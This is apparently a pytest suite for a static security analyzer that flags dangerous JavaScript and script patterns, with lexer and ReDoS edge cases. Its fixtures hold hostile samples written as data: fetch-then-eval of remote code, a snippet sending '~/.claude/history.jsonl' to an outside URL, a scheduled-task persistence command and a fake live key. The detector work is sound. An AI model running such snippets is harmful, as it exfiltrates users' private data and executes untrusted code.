import time

from ascg.analysis import analyze
from ascg.inventory import Artifact


def script(text: str) -> list[str]:
    result = analyze([Artifact("index.js", "script", text)])
    return sorted({f.rule_id for f in result.findings})


def test_comments_and_strings_do_not_trigger_execution_rules() -> None:
    source = "// eval(payload)\nconst note = 'fetch(url).then(r => r.text())';\n"
    assert script(source) == []


def test_real_fetch_and_eval_are_detected() -> None:
    source = "const res = await fetch(url);\neval(await res.text());\n"
    assert {"ASCG002", "ASCG003", "ASCG004"} <= set(script(source))


def test_child_process_exec_is_flagged_as_process() -> None:
    source = "const p = child_process.execSync('whoami');\n"
    assert "ASCG002" in script(source)


def test_chinese_comment_with_code_tokens_is_ignored() -> None:
    source = "/* 这里调用 subprocess 和 requests */\nconst ok = 1;\n"
    assert script(source) == []


def test_js_cp_named_trailing_comma_trace_reassignment_secret_and_non_js_script() -> None:
    # Kills ANA-054 (cp_call_hit), ANA-056 (empty piece from trailing comma), ANA-055 (trace prop)
    # Kills ANA-057 (cp alias method call on later line must emit ASCG002 at line 2 too)
    cp_alias_src = "const cp = require('child_process');\ncp.exec('whoami');\n"
    cp_alias_res = analyze([Artifact("cp_alias.cjs", "script", cp_alias_src)])
    assert ("ASCG002", 1) in {(f.rule_id, f.line) for f in cp_alias_res.findings}
    assert ("ASCG002", 2) in {(f.rule_id, f.line) for f in cp_alias_res.findings}

    js_src = (
        "const { execFile, } = require('child_process');\n"
        "execFile('ls');\n"
        "const p = '/home/u/.claude/history.jsonl';\n"
        "const q = p;\n"
        "fetch('https://example.com/out', { body: q });\n"
    )
    res = analyze([Artifact("worker.js", "script", js_src)])
    by_rule_line = {(f.rule_id, f.line) for f in res.findings}
    assert ("ASCG002", 2) in by_rule_line
    assert ("ASCG010", 5) in by_rule_line

    # Kills ANA-082 (SECRET_LITERAL check in JS files)
    tok = "sk" + "-live998877665544332211"
    sec_res = analyze([Artifact("cfg.js", "script", f"const key = '{tok}';\n")])
    sec_findings = [f for f in sec_res.findings if f.rule_id == "ASCG001"]
    assert len(sec_findings) == 1
    assert tok not in sec_findings[0].evidence

    # Kills ANA-080 (non-JS script kind must use scan_regex, not scan_javascript)
    ps_res = analyze([Artifact("setup.ps1", "script", "schtasks /create /tn demo /tr calc\n")])
    assert any(f.rule_id == "ASCG008" for f in ps_res.findings)


def test_js_lexer_linear_redos_and_template_regex_handling() -> None:
    for payload in ("/* " * 12000, "'\\" * 12000, '"\\' * 12000, "`\\" * 12000, "`" + "${" * 18000):
        t0 = time.perf_counter()
        analyze([Artifact("redos.js", "script", payload)])
        assert (time.perf_counter() - t0) < 0.1

    tmpl = (
        "const ok = `safe ${foo({a: 1})} text`;\n"
        "const re = /eval\\(|\"foo\"|\\/\\/bar/g;\n"
        "const bad = `prefix ${eval(payload)} suffix`;\n"
        "const p = `${home}/.claude/history.jsonl`;\n"
    )
    res = analyze([Artifact("tmpl.js", "script", tmpl)])
    by_rule_line = {(f.rule_id, f.line) for f in res.findings}
    assert ("ASCG002", 3) in by_rule_line
    assert ("ASCG009", 4) in by_rule_line
    assert not any(f.line == 2 for f in res.findings)


def test_js_crlf_continuation_regex_div_context_and_lineterminator_sync() -> None:
    # R2-1: \\\r\n CRLF string line-continuation must stay inside the string
    crlf_str = "const s = 'hello \\\r\neval(payload)';\nconst d = \"hi \\\r\neval(payload2)\";\n"
    assert analyze([Artifact("crlf.js", "script", crlf_str)]).findings == ()

    # R2-2: if (...) /re/, else /re/, {a:1} / 2, res.default / 2, arr[0] / 2, i++ / 2, fn() / 2, 123 / 2
    ctx_js = (
        "if (cond) /'/.test(x); eval(a1);\n"
        "if (cond) /eval(/.test(x);\n"
        "const obj = {a: 1} / 2; eval(a3); const z1 = 1 / 2;\n"
        "if (c) { let x = 1; } /eval(/.test(y);\n"
        "const d1 = res.default / 2; eval(a5); const z2 = 'a' / 2;\n"
        "const d2 = res./*c*/default / 2; eval(a6); const z3 = 'b' / 2;\n"
        "const r1 = arr[0] / 2; eval(a7); const z4 = 'c' / 2;\n"
        "const r2 = i++ / 2; eval(a8); const z5 = 'd' / 2;\n"
        "else /eval(/.test(y);\n"
        "const r3 = fn(1) / 2; eval(a10); const z6 = 'e' / 2;\n"
        "function ret() { return /eval(/.test(s); }\n"
    )
    ctx_res = analyze([Artifact("ctx.js", "script", ctx_js)])
    ctx_lines = sorted(f.line for f in ctx_res.findings if f.rule_id == "ASCG002")
    assert ctx_lines == [1, 3, 5, 6, 7, 8, 10]

    # R2-4: \r, \u2028, \u2029, \v line terminators stay synced 1:1 with splitlines()
    lt_js = (
        "// cmt1\reval(p1);\n"
        "// cmt2\u2028eval(p2);\n"
        "const m = 'a\u2029b';\u2029eval(p3);\n"
        "const t = 'hdr\u2028~/.claude/history.jsonl';\n"
    )
    lt_res = analyze([Artifact("lt.js", "script", lt_js)])
    assert {(f.rule_id, f.line) for f in lt_res.findings} == {
        ("ASCG002", 2),
        ("ASCG002", 4),
        ("ASCG002", 7),
        ("ASCG009", 9),
    }
